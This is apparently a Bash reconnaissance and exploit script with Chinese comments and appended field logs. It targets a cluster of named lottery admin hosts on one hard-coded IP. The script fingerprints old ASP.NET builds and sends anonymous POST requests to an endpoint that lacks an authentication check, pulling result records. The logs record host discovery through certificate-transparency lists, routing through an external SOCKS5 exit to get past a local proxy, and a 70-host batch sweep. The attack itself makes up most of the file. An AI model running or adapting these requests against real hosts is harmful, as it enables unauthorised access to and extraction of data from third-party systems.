#!/usr/bin/env bash
# ============================================================
# IIS10/ASP.NET 彩票站群后台报表接口 —— /ResultHistory/Lotteryresult4User1 匿名读开奖记录
# 前置：站点可达；无需账号 / Cookie / Token
# 关键：POST + application/x-www-form-urlencoded（GET 返回 405，属方法检查，不作否定证据）
# ============================================================
TARGETS=(
  "27832858-lys8.mm5555.co"
  "68014939-lys8.cc5555.co"
  "83611409-cey6.mm5555.co"
  "aa1.cc5555.co"
)
LOTTERY_TYPE="${LOTTERY_TYPE:-JND282}"   # 彩种代码，换站时从 /Home/Index22 或 /default/js/resultHistory1.js 取真实值
ROWS="${ROWS:-20}"                       # 全量拉取直接给 rows=9999
TS=$(date +%Y%m%d%H%M%S)

for H in "${TARGETS[@]}"; do
  OUT="rh_${H//[^A-Za-z0-9]/_}_${TS}.json"
  echo "=== $H ==="
  IP="${IP:-177.4.34.52}"                # 现查 DNS/DoH，不要写死；会随品牌码迁移

  # ---- 0) 构建指纹（先判这个 Host 上活的是哪套后台，旧构建才有该控制器） ----
  echo "指纹 GET /Member/Index -> $(curl -sk --noproxy '*' --resolve "$H:443:$IP" \
        -o /tmp/$H.idx -w '%{http_code}|%{size_download}' "https://$H/Member/Index")"
  grep -o '<title>[^<]*</title>' /tmp/$H.idx 2>/dev/null | head -1
  #   旧彩票后台构建：200 / 7510B ~ 7761B，<title>管理员登录</title>
  #   youlai SPA   ：约 2051B，非本漏洞面

  # ---- 1) 主请求：匿名拉报表数据 ----
  res=$(curl -sk --noproxy '*' --max-time 25 --resolve "$H:443:$IP" -o "$OUT" \
        -w '%{http_code}|%{size_download}|%{time_total}|%{content_type}' \
        -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
        --data "start=1&rows=${ROWS}&sort=Installments&order=desc&lotteryType=${LOTTERY_TYPE}" \
        "https://$H/ResultHistory/Lotteryresult4User1")
  echo "POST /ResultHistory/Lotteryresult4User1 -> $res"
  echo "SHA1: $(sha1sum "$OUT" 2>/dev/null | cut -d' ' -f1)"
  head -c 500 "$OUT"; echo

  # ---- 2) 判据：total 与 Records ----
  echo -n "total="; grep -o '"total":[0-9]*' "$OUT" | head -1 | cut -d: -f2
  echo "前 3 条期号/结果:"
  grep -o '"OpenResult":"[^"]*","Installments":"[0-9]*"' "$OUT" | head -3
  grep -o '"Installments":"[0-9]*"' "$OUT" | head -3

  # ---- 3) 方法口径 + 负控 + 鉴权粒度对照 ----
  echo "GET 同路径          -> $(curl -sk --noproxy '*' --resolve "$H:443:$IP" -o /dev/null -w '%{http_code}/%{size_download}' "https://$H/ResultHistory/Lotteryresult4User1")   # 期望 405/0"
  echo "负控 不存在Action   -> $(curl -sk --noproxy '*' --resolve "$H:443:$IP" -o /dev/null -w '%{http_code}/%{size_download}' "https://$H/Home/NoSuchActionXyz")   # 期望 404/0"
  echo "对照 需鉴权Action   -> $(curl -sk --noproxy '*' --resolve "$H:443:$IP" -o /dev/null -w '%{http_code}|%{redirect_url}' "https://$H/IntimeSheet/Index")   # 期望 302 -> /Member/Index?ReturnUrl=..."
  echo "对照 AgentTopMenu   -> $(curl -sk --noproxy '*' --resolve "$H:443:$IP" -o /dev/null -w '%{http_code}|%{redirect_url}' "https://$H/Agent/AgentTopMenu")      # 期望 302 -> .../Member/Index?ReturnUrl=%2FAgent%2FAgentTopMenu
  echo
done

# ------------------------------------------------------------
# 实测记录（2026-11-05，177.4.34.52，零 Cookie，无 Set-Cookie）
#   GET  /                                    ->
#        27832858-lys8.mm5555.co : 200 7761B  <title>管理员登录</title>  (Server: Microsoft-IIS/10.0)
#        aa1.cc5555.co          : /Member/Index 200 7510B  <title>管理员登录</title>
#                                 Server: Microsoft-IIS/10.0 / X-Powered-By: ASP.NET
#   POST /ResultHistory/Lotteryresult4User1   -> 200 29730B  application/json; charset=utf-8
#        SHA1=57F25B437874513612FDD3DA7F8C651428FFC646
#        {"total":209,"data":{"TotalAmount":209,"Records":[
#          {"dayweek":"10-10 六 19:43","OpenResult":"4,8,2","Installments":"3492376",
#           "RndNum":"","LotteryTime":"2026-10-10 19:43:30.000000","Status":1}, ...]}}
#   GET  /ResultHistory/Lotteryresult4User1   -> 405 0B      (POST-only)
#   GET  /Home/NoSuchActionXyz                -> 404 0B      (负控：404 语义正常)
#
# 原始请求：
#   POST /ResultHistory/Lotteryresult4User1 HTTP/1.1
#   Host: 27832858-lys8.mm5555.co
#   Content-Type: application/x-www-form-urlencoded
#   Content-Length: 78
#
#   start=1&rows=20&sort=Installments&order=desc&lotteryType=JND282
# ------------------------------------------------------------
# 追加：cey6 品牌码 vhost 复验（2026-11-05 01:0x~01:2x UTC，外部 SOCKS5 出口）
#   HOST: 83611409-cey6.mm5555.co -> 177.4.34.52（该 IP 的默认 TLS 绑定 vhost，新品牌码）
#   POST /ResultHistory/Lotteryresult4User1
#        body: start=1&rows=20&sort=Installments&order=desc&lotteryType=JND282
#        -> 200 29730 application/json  {"total":209,...}
#        SHA1=57F25B437874513612FDD3DA7F8C651428FFC646
#        （与 lys8 站逐字节相同 → 不同品牌码 vhost 共用同一后端数据源，一处漏挂全部镜像可读）
#
#   本机 mihomo 会按 *.mm5555.co 的 SNI 劫持，此时 --noproxy 直连拿到的是本地代理的响应，必须走外部出口：
#     curl -sk --proxy socks5://<EXIT_IP>:1080 \
#          --resolve 83611409-cey6.mm5555.co:443:177.4.34.52 \
#          -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
#          --data 'start=1&rows=20&sort=Installments&order=desc&lotteryType=JND282' \
#          https://83611409-cey6.mm5555.co/ResultHistory/Lotteryresult4User1
#   注意：必须用 --proxy socks5://（本地解析）而不是 socks5h://，否则 --resolve 不生效；
#         出口成功约 5~7 成，失败重试。
# ------------------------------------------------------------
# 追加：新 Host aa1.cc5555.co（旧构建迁移，2026-11-05 14:30 前后 +08，finding 942）
#   发现路径：certspotter CT 清单 134 个候选 Host → dns.google DoH 解析，aa1.cc5555.co 落到 177.4.34.52；
#             该 Host 不在既有 10 vhost 矩阵内。
#   构建指纹：GET /Member/Index -> 200 7510B  <title>管理员登录</title>
#             Server: Microsoft-IIS/10.0 / X-Powered-By: ASP.NET
#             （对照：同 IP 其余 vhost 首页已是 2051B 的 youlai SPA → 该 Host 承载的是旧彩票后台构建）
#   匿名读数据：POST /ResultHistory/Lotteryresult4User1
#             -> 200 / 29730B / application/json
#                {"total":209,"data":{"TotalAmount":209,"Records":[
#                  {"dayweek":"10-10 六 19:43","OpenResult":"4,8,2","Installments":"3492376",
#                   "LotteryTime":"2026-10-10 19:43:30.000000","Status":1}, ...]}}
#                SHA1=57F25B437874513612FDD3DA7F8C651428FFC646
#                （与历史 7761B 基线逐字节一致 → 同一套代码/数据源迁到新 Host）
#   鉴权粒度对照：GET /Agent/AgentTopMenu -> 302
#                Location: https://aa1.cc5555.co/Member/Index?ReturnUrl=%2FAgent%2FAgentTopMenu
#                （同一后台其它 Action 仍要求身份 → 漏的是 Lotterresult4User1 这一处 Action 鉴权，不是全站裸奔）
#   产物：D:\Atrex\ARTEX\ARTEX\app\data\tasks\19\relo7761\（aa1_lot4u.json / aa1_memberindex.bin）
#   教训：旧构建不会消失，会迁到同 IP 的新品牌码 Host；vhost 清单必须从 CT 日志持续扩增后逐站复测。
# ------------------------------------------------------------
# 追加：10 个新登记品牌码 vhost 批量复现（2026-11-06 02:25~02:42，finding 983 / task#19）
#   背景：同一 IP（177.4.34.52）上按证书/CT 清单凑出 70 个品牌码 vhost，GET / 全部 200/7761B
#         <title>管理员登录</title>（整批旧族构建）；GET /Home/Index11 70/70 均 200/12579B 同 SHA1
#         E922F10CBE0FF6914BEBC403675942AE5903DC22。
#   本接口：对其中 10 个新登记 vhost 逐个 POST 同 body ->
#        10/10 全部 200 / 29730B / application/json / SHA1 57F25B437874513612FDD3DA7F8C651428FFC646
#        {"total":209,"data":{"TotalAmount":209,"Records":[
#          {"dayweek":"10-10 六 19:43","OpenResult":"4,8,2","Installments":"3492376",...}]}}
#   对照（每站同验）：GET /Member/Info、/IntimeSheet/Index、POST /Agent/AccountSumStatics
#        均 302 → https://<vhost>/Member/Index?ReturnUrl=<原路径>，负控 /zz9nx-artex-not-exist9.json → 404/len0
#   → 结论：数据面不是单站遗漏，随新 vhost 登记即成批复制；每发现一个新品牌码 Host 都要单独复测，
#     不要假设"上一站已修/别的站也一样"。
#   纪律：并发 1、≥1.2s/发，199 发零 403、零 GEO 拦截。
#   台账：tasks\19\i_vhostsweep2\r.jsonl（199 行）、bodies\（含 .hdr）、Atier.txt（70 vhost 名单）
#   姊妹条目：/Home 控制器 4 Action 鉴权缺失见 iis-aspnet-lottery-admin-home-controller-anon-action-route-l
# ------------------------------------------------------------